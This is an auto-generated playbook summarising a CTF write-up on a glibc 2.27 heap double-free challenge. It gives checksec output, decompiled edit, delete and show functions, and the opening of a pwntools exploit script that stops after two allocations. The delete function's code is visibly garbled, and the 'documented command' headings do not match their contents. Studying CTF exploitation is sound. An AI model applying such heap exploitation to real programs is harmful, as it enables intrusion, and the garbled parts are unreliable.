# Double Free

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EF1F3E96FE146AB9`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/Heap/GLIBC 2.27/Double Free/swpuctf_pwn_p1KkHeap/README.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Heap/GLIBC%202.27/Double%20Free/swpuctf_pwn_p1KkHeap/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Public ctf collection write-up for Double Free.

## Concept

This binary had the vulnerability in the edit function:- Since we have Use After Free for the edit and show this will be our cue.

## Objective

Reproduce the documented solution for Double Free and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

pwntools, checksec

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ➜ swpuctf_pwn_p1KkHeap checksec p1KkHeap
[*] '/home/d4mianwayne/Pwning/heap/tcache/swpuctf/swpuctf_pwn_p1KkHeap/p1KkHeap'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
int __fastcall edit(__int64 a1, __int64 a2)
{
  unsigned __int64 index; // [rsp+8h] [rbp-8h]

  printf("id: ", a2);
  index = read_int();
  if ( index > 7 )
    error();
  printf("content: ");
  read(0, heap_list[index], (int)size_list[index]);
  return puts("Done!");
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```c
int __fastcall delete(__int64 a1, __int64 a2)
{
  unsigned __int64 index; // [rsp+8h] [rbp-8h]

  if ( free_count  7 )
    error();
  free(heap_list[index]);
  size_list[index] = 0;
  --free_count;
  return puts("Done!");
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```c
int __fastcall show(__int64 a1, __int64 a2)
{
  unsigned __int64 index; // [rsp+8h] [rbp-8h]

  printf("id: ", a2);
  index = read_int();
  if ( index > 7 )
    error();
  printf("content: ");
  puts((const char *)heap_list[index]);
  return puts("Done!");
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```py
from pwn import *  
  
#sh = process('./p1KkHeap')  
context(arch='amd64',os='linux')  
p = process("./p1KkHeap", env={"LD_PRELOAD":"./libc.so.6"})
#libc_path = '/lib/x86_64-linux-gnu/libc-2.27.so'  
libc_path = './libc.so.6'  
libc = ELF(libc_path)  
malloc_hook_s = libc.symbols['__malloc_hook']  
open_s = libc.sym['open']  
read_s = libc.sym['read']  
write_s = libc.sym['write']  
  
def create(size):  
   p.sendlineafter('Your Choice:','1')  
   p.sendlineafter('size:',str(size))  
  
def show(index):  
   p.sendlineafter('Your Choice:','2')  
   p.sendlineafter('id:',str(index))  
  
def edit(index,content):  
   p.sendlineafter('Your Choice:','3')  
   p.sendlineafter('id:',str(index))  
   p.sendafter('content:',content)  
  
def delete(index):  
   p.sendlineafter('Your Choice:','4')  
   p.sendlineafter('id:',str(index))
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```py
create(0x100)  # Chunk 1
create(0x18)   # Chunk 2
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/Heap/GLIBC 2.27/Double Free/swpuctf_pwn_p1KkHeap/README.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Heap/GLIBC%202.27/Double%20Free/swpuctf_pwn_p1KkHeap/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
